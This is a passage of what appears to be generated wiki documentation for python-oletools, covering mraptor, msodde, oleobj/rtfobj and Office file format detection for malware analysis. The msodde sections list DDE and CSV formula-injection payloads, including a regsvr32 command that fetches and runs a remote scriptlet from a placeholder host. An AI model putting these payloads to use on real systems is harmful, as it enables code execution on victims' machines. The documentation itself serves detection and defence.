```

Sources: [oletools/mraptor.py:176-225]()

## Usage

### Command Line Interface

MacroRaptor can be used as a command-line tool to scan Office documents:

```
mraptor [options] <filename> [filename2 ...]
```

#### Options

- `-r`: Find files recursively in subdirectories
- `-z PASSWORD`: If the file is a zip archive, open all files using the provided password
- `-f PATTERN`: If the file is a zip archive, open files matching the pattern
- `-m`, `--matches`: Show matched strings that triggered detection
- `-l LEVEL`: Set logging level (debug/info/warning/error/critical)

Sources: [oletools/mraptor.py:236-247](), [oletools/mraptor.py:230-346]()

### Output and Exit Codes

MacroRaptor outputs a table with the following columns:
- Result: The overall result of the analysis
- Flags: The A/W/X flags indicating detected capabilities
- Type: The file type
- File: The analyzed file path

Exit codes provide programmatic access to results:
- 0: No macros detected
- 1: Not an MS Office file
- 2: Macros found but not suspicious
- 10: Error occurred during analysis
- 20: Suspicious macros detected

Sources: [oletools/mraptor.py:259-262](), [oletools/mraptor.py:146-173]()

## Integration with oletools

MacroRaptor is part of the oletools ecosystem and works in conjunction with other components:

```mermaid
flowchart TD
    subgraph "oletools Components"
        oleid["oleid\nOLE Security Indicators"]
        olevba["olevba\nVBA Macro Extraction/Analysis"]
        mraptor["mraptor\nMalicious Macro Detection"]
        msodde["msodde\nDDE Link Analysis"]
        other["Other oletools\nComponents"]
    end
    
    InputFile["Office Document"] --> oleid
    InputFile --> olevba
    olevba --> mraptor
    InputFile --> msodde
    
    mraptor --> SecurityReport["Security Assessment"]
    oleid --> SecurityReport
    msodde --> SecurityReport
    other --> SecurityReport
```

MacroRaptor relies on `olevba` for VBA code extraction and uses similar pattern detection techniques but with a specific focus on identifying the most dangerous combinations of behaviors.

Sources: [oletools/mraptor.py:91-93]()

## Internal Implementation

MacroRaptor implements its detection through regular expression pattern matching against VBA code:

1. The code first extracts VBA macros using the `olevba` module
2. It collapses long lines to handle obfuscation techniques
3. Regular expressions are used to search for suspicious patterns
4. If patterns matching both auto-execution and dangerous operations are found, the macro is flagged as suspicious

The primary scanning logic is contained in the `scan` method of the `MacroRaptor` class, which checks the VBA code against each pattern category and sets the appropriate flags.

Sources: [oletools/mraptor.py:197-218]()

## Example Use Cases

MacroRaptor is particularly useful in:

- Email security gateways to scan Office attachments
- Malware analysis pipelines
- Incident response investigations
- Automated document scanning systems

For integration with email systems, see the `mraptor_milter` component mentioned in the repository architecture diagrams.

## Comparison with Other oletools Components

| Tool | Focus | Use Case |
|------|-------|----------|
| mraptor | Quick detection of potentially malicious macros | Threat triage, automated scanning |
| olevba | Full VBA macro extraction and analysis | Detailed macro analysis, deobfuscation |
| oleid | General OLE security indicators | Initial document assessment |
| msodde | Dynamic Data Exchange link detection | Detecting DDE-based attacks |

Sources: [oletools/mraptor.py:3-6]()

## Limitations and Considerations

- MacroRaptor focuses on specific patterns and may not detect highly obfuscated code
- It may produce false positives for legitimate macros that use similar functions
- The tool does not analyze the actual behavior of macros, only their static code

For a more comprehensive analysis, consider using MacroRaptor in combination with other oletools components like `olevba` and `oleid`.

---

# Page: msodde - DDE Link Analysis

# msodde - DDE Link Analysis

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [tests/msodde/test_basic.py](tests/msodde/test_basic.py)
- [tests/msodde/test_csv.py](tests/msodde/test_csv.py)
- [tests/test-data/msodde/dde-in-csv.csv](tests/test-data/msodde/dde-in-csv.csv)

</details>



## Purpose and Scope

`msodde` is a specialized tool within the python-oletools suite designed to detect and extract Dynamic Data Exchange (DDE) links from Microsoft Office documents. DDE is a protocol that allows data to be shared between applications, but it can also be exploited for malicious purposes, such as executing arbitrary commands. This tool helps security analysts identify potentially dangerous DDE commands embedded in various Office file formats.

For information about extracting and analyzing VBA macros, see [olevba - VBA Macro Analysis](#2.1). For information about embedded objects, see [oleobj and rtfobj - Object Extraction](#2.5).

Sources: [tests/msodde/test_basic.py:7-7](), [tests/msodde/test_csv.py:4-4]()

## File Format Support

`msodde` can analyze DDE links in a wide range of file formats:

| File Format | Extensions | Description |
|-------------|------------|-------------|
| OLE files | .doc, .xls, .ppt | Legacy Office binary format |
| OpenXML files | .docx, .xlsx, .pptx, .docm, .xlsm, .xlsb | Modern Office XML-based format |
| RTF files | .rtf | Rich Text Format |
| XML files | .xml | XML-based Office formats |
| CSV files | .csv | Comma-separated values |

The tool can also handle encrypted Office files if the appropriate libraries are installed.

Sources: [tests/msodde/test_basic.py:38-96](), [tests/msodde/test_basic.py:187-197](), [tests/msodde/test_basic.py:202-214]()

## Architecture and Processing Flow

The following diagram illustrates how `msodde` fits into the oletools ecosystem and how it processes files:

```mermaid
flowchart TD
    subgraph "msodde Processing Flow"
        input["Input File"]
        file_detection["File Type Detection"]
        process_call["process_maybe_encrypted()"]
        parsing["Format-specific Parsing"]
        filter["Field Filtering"]
        output["Output DDE Links"]
        
        input --> file_detection
        file_detection --> process_call
        process_call --> parsing
        parsing --> filter
        filter --> output
    end

    subgraph "Format-specific Handlers"
        ole["OLE Document\nParser"]
        openxml["OpenXML\nParser"]
        rtf["RTF\nParser"]
        xml["XML\nParser"]
        csv["CSV\nParser"]
    end

    subgraph "Dependencies"
        ooxml["ooxml Module"]
        crypto["crypto Module"]
    end

    parsing --> ole
    parsing --> openxml
    parsing --> rtf
    parsing --> xml
    parsing --> csv
    
    openxml --> ooxml
    process_call --> crypto
```

Sources: [tests/msodde/test_basic.py:111-128]()

## Main Components

### Core Functions

The main components of `msodde` are:

```mermaid
classDiagram
    class msodde {
        process_maybe_encrypted(filename, field_filter_mode)
        process_file(filename, field_filter_mode)
        process_args(args)
    }
    
    class FilterModes {
        FIELD_FILTER_BLACKLIST
        FIELD_FILTER_DDE
    }
    
    class Parsers {
        Parse_OLE()
        Parse_OpenXML()
        Parse_RTF()
        Parse_XML()
        Parse_CSV()
    }
    
    msodde --> FilterModes: uses
    msodde --> Parsers: contains
```

- `process_maybe_encrypted`: Main entry point that handles both encrypted and unencrypted files
- `process_file`: Processes unencrypted files
- `process_args`: Processes command-line arguments

Sources: [tests/msodde/test_basic.py:115-116](), [tests/msodde/test_csv.py:91-94]()

### Field Filter Modes

The tool supports different filtering modes to control what's extracted from documents:

1. **FIELD_FILTER_BLACKLIST**: Extracts fields that match a blacklist of potentially malicious patterns
2. **FIELD_FILTER_DDE**: Only extracts fields that specifically contain DDE commands

These filtering modes help reduce false positives and focus on relevant content.

Sources: [tests/msodde/test_basic.py:116](), [tests/msodde/test_basic.py:228-229]()

## Command-Line Usage

`msodde` can be used from the command line to analyze files:

```
msodde [options] <filename>
```

Common options:
- `-l, --log-level`: Set the logging level (e.g., debug, info, warning)

Example:
```
msodde suspicious_document.docx
```

Sources: [tests/msodde/test_csv.py:87-94]()

## CSV File Analysis

`msodde` has specialized capabilities for detecting DDE commands in CSV files, which can be particularly dangerous as CSV files are often trusted implicitly.

### CSV DDE Format Detection

The tool uses regular expressions to identify DDE commands in CSV files, looking for patterns like:

- `=cmd|'/c calc'!A0`
- `@SUM(cmd|'/c calc'!A0)`
- `"=cmd|'/c calc'!A0"`
- `+cmd|'/c calc'!A0`
- `-cmd|'/c calc'!A0`

These DDE commands can be hidden within various CSV formatting conventions, including:
- Different delimiters (comma, tab, semicolon, pipe, etc.)
- Different quoting styles (with or without quotes)
- Commands at different positions within the file

Sources: [tests/msodde/test_csv.py:115-124](), [tests/msodde/test_csv.py:20-67](), [tests/test-data/msodde/dde-in-csv.csv:1-1]()

## Encrypted File Handling

`msodde` attempts to decrypt encrypted Office files. This requires the `msoffcrypto` library to be installed.

When an encrypted file is encountered:
1. The tool tries to decrypt it using available passwords
2. If decryption is successful, it proceeds with analyzing the decrypted content
3. If decryption fails, it reports an error

For files encrypted with standard Office 2010+ encryption (CryptoApi RC4), the tool can attempt automatic decryption with common passwords.

Sources: [tests/msodde/test_basic.py:91-109](), [tests/msodde/test_basic.py:131-146]()

## Output Format

The output of `msodde` is a list of DDE links found in the document, one per line. For example:

```
cmd '/k ..\..\..\..\Windows\System32\calc.exe'
```

Each line represents a potential security risk, as it could execute commands on the user's system when the document is opened.

Sources: [tests/msodde/test_basic.py:152-156](), [tests/msodde/test_basic.py:173-175]()

## Integration with oletools

### Using msodde Programmatically

`msodde` can be imported and used programmatically in Python scripts:

```python
from oletools import msodde

# Process a file with blacklist filtering
output = msodde.process_maybe_encrypted(
    'suspicious.docx', 
    field_filter_mode=msodde.FIELD_FILTER_BLACKLIST
)

# Process the DDE links
for dde_link in output.splitlines():
    print(f"Found DDE link: {dde_link}")
```

### Relationship to Other oletools Components

```mermaid
flowchart LR
    subgraph "Core Libraries"
        ftguess["ftguess\n(File Type Detection)"]
        ooxml["ooxml\n(OpenXML Parsing)"]
        crypto["crypto\n(Decryption Support)"]
    end
    
    subgraph "Core Analysis Tools"
        olevba["olevba\n(VBA Macro Analysis)"]
        oleid["oleid\n(Security Indicators)"]
        msodde["msodde\n(DDE Link Analysis)"]
        oleobj["oleobj\n(Object Extraction)"]
        rtfobj["rtfobj\n(RTF Object Analysis)"]
    end
    
    ftguess --> msodde
    ooxml --> msodde
    crypto --> msodde
    
    msodde --> oleid: "provides DDE indicators"
```

Sources: [tests/msodde/test_basic.py:9-20]()

## Common DDE Link Patterns

The tool detects various patterns of DDE links across different file formats:

### Word Documents
- `cmd /c calc.exe` - Launches the Windows calculator
- `cmd /c regsvr32 /s /n /u /i:http://RemoteIPAddress/SCTLauncher.sct scrobj.dll` - Downloads and executes code

### Excel Spreadsheets
- `=cmd|'/c calc.exe'!A0` - Executes calculator when the cell is evaluated

### CSV Files
- `=cmd|'/k \..\..\..\Windows\System32\calc.exe'!A0` - Executes calculator when the CSV is opened in Excel

Sources: [tests/msodde/test_csv.py:22-26](), [tests/msodde/test_basic.py:189-197]()

## Security Implications

DDE links can pose serious security risks because:

1. When a user opens a document containing DDE links, Office applications may prompt the user to "Update" or "Enable" content
2. If the user accepts, the DDE command is executed with the user's privileges
3. This can lead to arbitrary code execution, data exfiltration, or system compromise

`msodde` helps identify these risks before documents are opened in their native applications.

Sources: [tests/msodde/test_csv.py:116-119]()

---

# Page: oleobj and rtfobj - Object Extraction

# oleobj and rtfobj - Object Extraction

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [tests/oleobj/test_basic.py](tests/oleobj/test_basic.py)
- [tests/test-data/oleobj/embedded-simple-2007.odp](tests/test-data/oleobj/embedded-simple-2007.odp)
- [tests/test-data/oleobj/embedded-simple-2007.ods](tests/test-data/oleobj/embedded-simple-2007.ods)
- [tests/test-data/oleobj/embedded-simple-2007.odt](tests/test-data/oleobj/embedded-simple-2007.odt)

</details>



This document covers the `oleobj` and `rtfobj` tools in the Python-oletools package, which are specialized for extracting embedded objects from OLE/Office files and RTF files respectively. These tools can help security analysts and malware researchers discover potentially malicious content embedded in documents without needing to open them in Office applications.

For related analysis tools focusing on VBA macros, see [olevba - VBA Macro Analysis](#2.1). For dynamic data exchange links, see [msodde - DDE Link Analysis](#2.4).

## Overview of Embedded Objects

Documents can contain various embedded objects that may pose security risks:

```mermaid
graph LR
    subgraph "Document Types"
        OLE["OLE (.doc/.xls/.ppt)"]
        OOXML["Office Open XML (.docx/.xlsx/.pptx)"]
        ODT["OpenDocument (.odt/.ods/.odp)"]
        RTF["Rich Text Format (.rtf)"]
    end

    subgraph "Embedded Objects"
        exe["Executable Files (.exe)"]
        lnk["Shell Link Files (.lnk)"]
        txt["Text Files (.txt)"]
        swf["Flash Files (.swf)"]
        ole["Other OLE Objects"]
    end

    OLE --> exe
    OLE --> lnk
    OLE --> txt
    OLE --> swf
    OOXML --> txt
    OOXML --> ole
    ODT --> txt
    RTF --> exe
    RTF --> lnk
    RTF --> swf
```

Sources: [tests/oleobj/test_basic.py:20-48]()

## oleobj - OLE Object Extraction

The `oleobj` tool extracts embedded objects from various document formats including:
- Traditional Office formats (.doc, .xls, .ppt)
- Office Open XML formats (.docx, .xlsx, .pptx)
- OpenDocument formats (.odt, .ods, .odp)

### Command-line Usage

```
oleobj [options] <filename>
```

Common options:
- `-d <output_dir>`: Directory where extracted objects will be saved
- `-v`: Verbose mode
- `-i`: Display information without extracting (compatible with ripOLE)

### Workflow

```mermaid
flowchart TD
    InputFile["Input File"] --> process_file["process_file()"]
    process_file -->|Parse Document| FindObjects["Find Embedded Objects"]
    FindObjects --> get_sane_filenames["get_sane_embedded_filenames()"]
    get_sane_filenames --> SanitizedName["Sanitized Filename"]
    SanitizedName --> ExtractObject["Extract Object to File"]
    ExtractObject --> OutputFile["Output File: inputfile_objectname"]
    
    subgraph "Return Values"
        RETURN_DID_DUMP["RETURN_DID_DUMP: Object extracted"]
        RETURN_NO_DUMP["RETURN_NO_DUMP: No objects found"]
    end
    
    ExtractObject -->|Success| RETURN_DID_DUMP
    FindObjects -->|No objects| RETURN_NO_DUMP
```

Sources: [tests/oleobj/test_basic.py:63-76](), [tests/oleobj/test_basic.py:94-122]()

### Filename Sanitization

The `get_sane_embedded_filenames` function is crucial for safely extracting objects with valid filenames:

1. Takes up to three possible names as input:
   - Filename from the embedded object
   - Source path from the document
   - Temporary path
2. Prioritizes names with file extensions
3. Handles Unicode characters, replacing them with ASCII equivalents
4. Removes invalid path characters
5. Enforces maximum length restrictions
6. Generates unique names when all inputs are invalid or empty

Sources: [tests/oleobj/test_basic.py:162-218]()

## rtfobj - RTF Object Extraction

The `rtfobj` tool specializes in extracting objects from RTF (Rich Text Format) files, which store embedded content differently than OLE documents.

### Command-line Usage

```
rtfobj [options] <filename>
```

Common options:
- `-d <output_dir>`: Directory where extracted objects will be saved
- `-s`: Save the extracted objects to files
- `-v`: Verbose mode

## Integration with Other Tools

```mermaid
flowchart TD
    subgraph "Object Extraction"
        oleobj["oleobj"]
        rtfobj["rtfobj"]
    end
    
    subgraph "Analysis Tools"
        oleid["oleid - Security Indicators"]
        pyxswf["pyxswf - Flash Analysis"]
    end
    
    Document["Suspicious Document"] --> oleobj
    Document --> rtfobj
    
    oleobj --> ExtractedObjects["Extracted Objects"]
    rtfobj --> ExtractedObjects
    
    ExtractedObjects --> oleid
    ExtractedObjects -->|SWF Files| pyxswf
    
    oleid --> SecurityReport["Security Report"]
    pyxswf --> FlashAnalysis["Flash Content Analysis"]
```

## Test Coverage

The oletools test suite includes extensive tests for `oleobj` covering:

| Test Case | Description |
|-----------|-------------|
| Sample with EXE | Extracts calc.exe from .doc files |
| Sample with LNK | Extracts calc.lnk from .doc, .pps, .ppt |
| Unicode filenames | Correctly handles non-ASCII characters |
| Office 2007+ formats | Tests all modern Office formats (.docx, .xlsx, etc.) |
| OpenDocument formats | Tests .odt, .ods, .odp formats |
| Non-streamed extraction | Tests alternative extraction method |

Sources: [tests/oleobj/test_basic.py:20-48](), [tests/oleobj/test_basic.py:94-159]()

## Common Usage Scenarios

1. **Malware Analysis**: Extract embedded executables or scripts from suspicious documents
2. **Phishing Investigation**: Analyze documents with embedded link files (.lnk) that connect to malicious resources
3. **Forensic Analysis**: Extract and examine all objects from documents in investigations
4. **Automated Security Scanning**: Integrate with security pipelines to detect potentially malicious embedded objects

Sources: [tests/oleobj/test_basic.py:20-48]()

## Sample Output

When extracting an object with `oleobj`, the output file follows this naming convention:
```
{original_filename}_{embedded_object_name}
```

For example, extracting an embedded calculator from a Word document:
```
sample_with_calc_embedded.doc_calc.exe
```

Sources: [tests/oleobj/test_basic.py:142-143]()

---

# Page: File Format Support

# File Format Support

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [LICENSE.md](LICENSE.md)
- [MANIFEST.in](MANIFEST.in)
- [README.md](README.md)
- [oletools/LICENSE.txt](oletools/LICENSE.txt)
- [oletools/README.html](oletools/README.html)
- [oletools/README.rst](oletools/README.rst)
- [oletools/ftguess.py](oletools/ftguess.py)

</details>



This page provides a detailed overview of the file formats supported by the python-oletools package. It covers both the container formats and specific file types that can be analyzed, as well as how different tools in the package support various file formats. For information about specific tools and their functionality, see [Core Analysis Tools](#2).

## Container Formats

Oletools works with multiple container formats, which serve as the foundation for different file types. The primary container formats supported include:

```mermaid
graph TD
    subgraph "Container Types"
        OLE["OLE/CFB Container"]
        OOXML["OpenXML Container"]
        RTF["RTF Container"]
        FLAT["Flat XML"]
        ONE["OneNote"]
        PNG["PNG"]
    end

    OLE --> |"Binary format"| OLE_DESC["Compound File Binary Format\nUsed by Office 97-2003"]
    OOXML --> |"ZIP-based"| OOXML_DESC["ZIP with XML files\nUsed by Office 2007+"]
    RTF --> |"Text-based"| RTF_DESC["Rich Text Format\nText with formatting codes"]
    FLAT --> |"XML-based"| FLAT_DESC["Single XML file\nOffice Flat OPC format"]
    ONE --> |"Binary format"| ONE_DESC["OneNote Revision Store"]
    PNG --> |"Image format"| PNG_DESC["Limited support for detection"]
```

Sources: [oletools/ftguess.py:195-209]()

### OLE Container (Compound File Binary Format)

OLE (Object Linking and Embedding) files, also known as Compound File Binary Format (CFBF) or Structured Storage, are used primarily in Microsoft Office 97-2003 documents (.doc, .xls, .ppt) as well as other applications like MSI installers. This binary format organizes data in a hierarchical structure similar to a file system with storages (folders) and streams (files).

OLE files are identified by their file signature "D0 CF 11 E0" and are parsed using the `olefile` library.

Sources: [README.md:7-12](), [oletools/ftguess.py:310-340]()

### OpenXML Container

OpenXML (Office Open XML) is the format used by Microsoft Office 2007 and later versions. These files (.docx, .xlsx, .pptx, etc.) are essentially ZIP archives containing XML files and other assets. The structure includes:

- Content XML files (document.xml, workbook.xml, etc.)
- Relationship files (.rels) defining connections between parts
- [Content_Types].xml defining MIME types for parts
- Optional binary components (e.g., vbaProject.bin for macro code)

OpenXML files are detected by examining their ZIP structure and looking for specific XML files like "_rels/.rels".

Sources: [README.md:14-17](), [oletools/ftguess.py:387-444]()

### RTF Container

Rich Text Format (RTF) files use a text-based format with control codes for formatting. While simpler than OLE or OpenXML, RTF files can still contain embedded objects, including potentially malicious content. RTF files begin with the signature "{\\rt".

Sources: [oletools/ftguess.py:293-307]()

### Other Containers

- **Flat XML/FlatOPC**: Single XML files that represent Office documents without compression
- **OneNote**: Binary format used by Microsoft OneNote
- **PNG**: Image format with limited support (mainly for detection)

Sources: [oletools/ftguess.py:204-209](), [oletools/ftguess.py:690-723]()

## File Format Detection

Oletools uses the `ftguess` module to identify file types based on content rather than file extensions. This ensures accurate analysis even when files have incorrect or misleading extensions.

```mermaid
flowchart TD
    Input["Input File"] --> Analysis["Initial Analysis"]
    Analysis --> Signatures["Check File Signatures"]
    
    Signatures --> isOLE{"D0 CF 11 E0\n(OLE Signature)?"}
    Signatures --> isZIP{"ZIP Structure?"}
    Signatures --> isRTF{"{\\rt\n(RTF Signature)?"}
    Signatures --> isONE{"OneNote Signature?"}
    Signatures --> isPNG{"PNG Signature?"}
    Signatures --> isEXE{"MZ\n(EXE Signature)?"}
    
    isOLE -->|"Yes"| OLEAnalysis["OLE Analysis"]
    isZIP -->|"Yes"| ZIPAnalysis["ZIP Analysis"]
    isRTF -->|"Yes"| RTFAnalysis["RTF Analysis"]
    isONE -->|"Yes"| ONEAnalysis["OneNote Classification"]
    isPNG -->|"Yes"| PNGAnalysis["PNG Classification"]
    isEXE -->|"Yes"| EXEAnalysis["EXE Classification"]
    
    OLEAnalysis --> CLSID["Check Root CLSID"]
    CLSID --> OLEClassify["Classify OLE File\n(Word, Excel, PowerPoint, etc.)"]
    
    ZIPAnalysis --> CheckRels["Check _rels/.rels"]
    CheckRels --> isOOXML{"OpenXML Structure?"}
    isOOXML -->|"Yes"| ContentType["Check Content Types"]
    ContentType --> OOXMLClassify["Classify OpenXML File\n(docx, xlsx, pptx, etc.)"]
    
    RTFAnalysis --> RTFClassify["Classify as RTF"]    
```

Sources: [oletools/ftguess.py:790-859]()

## Supported File Types

### Microsoft Word Documents

| Format | Container | Extension | Characteristics | Class in ftguess |
|--------|-----------|-----------|-----------------|------------------|
| Word 97-2003 | OLE | .doc, .dot | CLSID: 00020906-0000-0000-C000-000000000046 | FType_Word97 |
| Word 6-7 | OLE | .doc, .dot | CLSID: 00020900-0000-0000-C000-000000000046 | FType_Word6 |
| Word 2007+ Document | OpenXML | .docx | No macros allowed | FType_Word2007 |
| Word 2007+ Macro-Enabled | OpenXML | .docm | Can contain VBA macros | FType_Word2007_Macro |
| Word 2007+ Template | OpenXML | .dotx | No macros allowed | FType_Word2007_Template |
| Word 2007+ Macro-Enabled Template | OpenXML | .dotm | Can contain VBA macros | FType_Word2007_Template_Macro |
| Rich Text Format | RTF | .rtf | Text-based format with formatting codes | FType_RTF |

Sources: [oletools/ftguess.py:485-547](), [oletools/ftguess.py:293-307]()

### Microsoft Excel Spreadsheets

| Format | Container | Extension | Characteristics | Class in ftguess |
|--------|-----------|-----------|-----------------|------------------|
| Excel 97-2003 | OLE | .xls, .xlt, .xla | CLSID: 00020820-0000-0000-C000-000000000046 | FType_Excel97 |
| Excel 5.0/95 | OLE | .xls, .xlt, .xla | CLSID: 00020810-0000-0000-C000-000000000046 | FType_Excel5 |
| Excel 2007+ Workbook | OpenXML | .xlsx | No macros allowed | FType_Excel2007_XLSX |
| Excel 2007+ Macro-Enabled | OpenXML | .xlsm | Can contain VBA macros | FType_Excel2007_XLSM |
| Excel 2007+ Binary | OpenXML | .xlsb | Binary format with potential macros | FType_Excel2007_XLSB |
| Excel 2007+ Template | OpenXML | .xltx | No macros allowed | FType_Excel2007_Template |
| Excel 2007+ Macro-Enabled Template | OpenXML | .xltm | Can contain VBA macros | FType_Excel2007_Template_Macro |
| Excel 2007+ Add-in | OpenXML | .xlam | Contains macros for Excel | FType_Excel2007_Addin_Macro |

Sources: [oletools/ftguess.py:551-620]()

### Microsoft PowerPoint Presentations

| Format | Container | Extension | Characteristics | Class in ftguess |
|--------|-----------|-----------|-----------------|------------------|
| PowerPoint 97-2003 | OLE | .ppt, .pps, .pot | CLSID: 64818D10-4F9B-11CF-86EA-00AA00B929E8 | FType_Powerpoint97 |
| PowerPoint 2007+ Presentation | OpenXML | .pptx | No macros allowed | FType_Powerpoint2007_Presentation |
| PowerPoint 2007+ Slideshow | OpenXML | .ppsx | No macros allowed | FType_Powerpoint2007_Slideshow |
| PowerPoint 2007+ Macro-Enabled | OpenXML | .pptm | Can contain VBA macros | FType_Powerpoint2007_Macro |
| PowerPoint 2007+ Macro-Enabled Slideshow | OpenXML | .ppsm | Can contain VBA macros | FType_Powerpoint2007_Slideshow_Macro |

Sources: [oletools/ftguess.py:623-670]()

### Other Supported Formats

| Format | Container | Extension | Characteristics | Class in ftguess |
|--------|-----------|-----------|-----------------|------------------|
| XPS | OpenXML | .xps | Fixed-Page Document | FType_XPS |
| MSI | OLE | .msi | Windows Installer Package | FType_MSI |
| OneNote | OneNote | .one | OneNote Revision Store | FType_OneNote |
| PE Executable | Binary | .exe, .dll, .sys | Windows executable | FType_EXE_PE |
| PNG | PNG | .png | Portable Network Graphics image | FType_PNG |

Sources: [oletools/ftguess.py:673-787]()

## Tool Support Matrix

The following matrix shows which oletools components support different file formats:

```mermaid
graph TD
    subgraph "File Formats"
        OLE["OLE (97-2003)\n.doc/.xls/.ppt"]
        OOXML["OpenXML (2007+)\n.docx/.xlsx/.pptx"]
        OOMACRO["OpenXML with Macros\n.docm/.xlsm/.pptm"]
        RTF["RTF Files\n.rtf"]
        XLSB["Excel Binary\n.xlsb"]
        FLATXML["Flat XML\n.xml"]
        XLM["XLM Macros"]
        MSI["MSI Installer"]
        SWF["Flash/SWF Objects"]
    end
    
    subgraph "Analysis Tools"
        olevba["olevba\nVBA Macro Analysis"]
        oleid["oleid\nSecurity Indicators"]
        mraptor["mraptor\nMalicious Macro Detection"]
        msodde["msodde\nDDE Link Analysis"]
        rtfobj["rtfobj\nRTF Object Analysis"]
        oleobj["oleobj\nOLE Object Extraction"]
        pyxswf["pyxswf\nSWF Analysis"]
    end
    
    subgraph "Structure Analysis Tools"
        olebrowse["olebrowse\nOLE Browser"]
        olemeta["olemeta\nMetadata Extraction"]
        oletimes["oletimes\nTimestamp Analysis"]
        oledir["oledir\nDirectory Entry Analysis"]
        olemap["olemap\nSector Map"]
    end
    
    OLE --- olevba
    OLE --- oleid
    OLE --- mraptor
    OLE --- msodde
    OLE --- oleobj
    OLE --- pyxswf
    OLE --- olebrowse
    OLE --- olemeta
    OLE --- oletimes
    OLE --- oledir
    OLE --- olemap
    
    OOXML --- olevba
    OOXML --- oleid
    OOXML --- msodde
    OOXML --- oleobj
    
    OOMACRO --- olevba
    OOMACRO --- oleid
    OOMACRO --- mraptor
    
    RTF --- msodde
    RTF --- rtfobj
    RTF --- pyxswf
    
    XLSB --- olevba
    XLSB --- oleid
    
    FLATXML --- olevba
    FLATXML --- msodde
    
    XLM --- olevba
    XLM --- mraptor
    
    MSI --- oleid
    
    SWF --- pyxswf
```

Sources: [README.md:77-99](), File Format Support Matrix diagram in provided context

## Feature Support by File Format

The following table summarizes which malware-related features can be analyzed in each file format:

| Feature | OLE (97-2003) | OpenXML (2007+) | RTF | XLSB | Flat XML | MSI |
|---------|---------------|----------------|-----|------|----------|-----|
| VBA Macros | ✓ (olevba) | ✓ (olevba) | - | ✓ (olevba) | ✓ (olevba) | - |
| XLM Macros | ✓ (olevba) | ✓ (olevba) | - | ✓ (olevba) | - | - |
| DDE Links | ✓ (msodde) | ✓ (msodde) | ✓ (msodde) | - | ✓ (msodde) | - |
| Embedded Objects | ✓ (oleobj) | ✓ (oleobj) | ✓ (rtfobj) | - | - | - |
| Flash Objects | ✓ (pyxswf) | - | ✓ (pyxswf) | - | - | - |
| Metadata Analysis | ✓ (olemeta) | - | - | - | - | - |
| Structure Analysis | ✓ (oledir, olemap) | - | - | - | - | - |

Sources: [README.md:77-99](), Threat Detection Capabilities diagram in provided context

## Threat Detection by File Format

Each file format can contain different types of potentially malicious content that oletools can detect:

```mermaid
flowchart LR
    subgraph "OLE Documents (97-2003)"
        OLE_VBA["VBA Macros"]
        OLE_XLM["XLM Macros"]
        OLE_DDE["DDE Links"]
        OLE_OBJ["Embedded Objects"]
        OLE_SWF["Flash Objects"]
    end
    
    subgraph "OpenXML Documents (2007+)"
        OOXML_VBA["VBA Macros\n(in macro-enabled formats)"]
        OOXML_XLM["XLM Macros\n(in Excel)"]
        OOXML_DDE["DDE Links"]
        OOXML_OBJ["Embedded Objects"]
    end
    
    subgraph "RTF Documents"
        RTF_DDE["DDE Links"]
        RTF_OBJ["Embedded Objects"]
        RTF_SWF["Flash Objects"]
    end
    
    subgraph "Detection Tools"
        OLE_VBA --> olevba["olevba"]
        OLE_XLM --> olevba
        OOXML_VBA --> olevba
        OOXML_XLM --> olevba
        
        OLE_VBA --> mraptor["mraptor"]
        OOXML_VBA --> mraptor
        OLE_XLM --> mraptor
        OOXML_XLM --> mraptor
        
        OLE_DDE --> msodde["msodde"]
        OOXML_DDE --> msodde
        RTF_DDE --> msodde
        
        OLE_OBJ --> oleobj["oleobj"]
        OOXML_OBJ --> oleobj
        
        RTF_OBJ --> rtfobj["rtfobj"]
        
        OLE_SWF --> pyxswf["pyxswf"]
        RTF_SWF --> pyxswf
        
        OLE_VBA --> oleid["oleid"]
        OLE_XLM --> oleid
        OLE_DDE --> oleid
        OLE_OBJ --> oleid
        OLE_SWF --> oleid
        OOXML_VBA --> oleid
        OOXML_XLM --> oleid
        OOXML_DDE --> oleid
        OOXML_OBJ --> oleid
    end
```

Sources: [README.md:77-99](), Threat Detection Capabilities diagram in provided context

## Limitations and Future Support

While oletools supports a wide range of formats, there are some limitations:

- **Encrypted files**: Limited support for encrypted Office documents
- **Newer Office formats**: Support for newer Office formats is continuously being added
- **Non-Office formats**: Limited support for non-Office formats like XPS and MSI

The oletools package is regularly updated to improve existing file format support and add support for new formats. Recent updates have added support for:

- OneNote (.one) files
- PNG detection
- MSI installer packages
- PowerPoint formats
- XLSB binary Excel format

Sources: [oletools/README.rst:41-56](), [oletools/ftguess.py:680-723]()

---

# Page: OLE File Structure Analysis

# OLE File Structure Analysis

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [oletools/ezhexviewer.py](oletools/ezhexviewer.py)
- [oletools/olebrowse.py](oletools/olebrowse.py)
- [oletools/oleform.py](oletools/oleform.py)
- [oletools/oleid.py](oletools/oleid.py)
- [oletools/olemeta.py](oletools/olemeta.py)
- [oletools/oletimes.py](oletools/oletimes.py)
- [oletools/pyxswf.py](oletools/pyxswf.py)
- [oletools/thirdparty/xxxswf/xxxswf.py](oletools/thirdparty/xxxswf/xxxswf.py)

</details>



This document explains the structure of OLE (Object Linking and Embedding) files and how python-oletools analyzes them. OLE files are compound file binary format documents used by Microsoft Office applications. Understanding their structure is essential for security analysis, digital forensics, and malware detection. For information about analysis of specific OLE content types like macros, see [Core Analysis Tools](#2).

## What is OLE File Structure?

OLE (Object Linking and Embedding) is a compound document format developed by Microsoft, used primarily in older Office document formats (.doc, .xls, .ppt). It provides a structured storage system similar to a file system within a single file, allowing multiple data streams and storages to be embedded in one document.

```mermaid
graph TD
    subgraph "OLE File Structure"
        Header["File Header"]
        FAT["File Allocation Table (FAT)"]
        DirEntries["Directory Entries"]
        miniStream["Mini Stream"]
        DiFAT["Double-Indirect FAT"]
        
        Header --> FAT
        Header --> DirEntries
        Header --> DiFAT
        DirEntries --> RootStorage["Root Storage"]
        RootStorage --> miniStream
        RootStorage --> Streams["Streams"]
        RootStorage --> SubStorages["Sub-Storages"]
        
        SubStorages --> NestedStreams["Nested Streams"]
    end
```

Sources: [oletools/olemeta.py:87-127](), [oletools/oletimes.py:86-106]()

## OLE Structure Components

OLE files consist of several key components that form a hierarchical structure:

| Component | Description |
|-----------|-------------|
| Header | Contains file signature, version, and pointers to other structures |
| FAT (File Allocation Table) | Tracks sector allocation and chaining |
| Directory Entries | Hierarchical structure of storages (folders) and streams (files) |
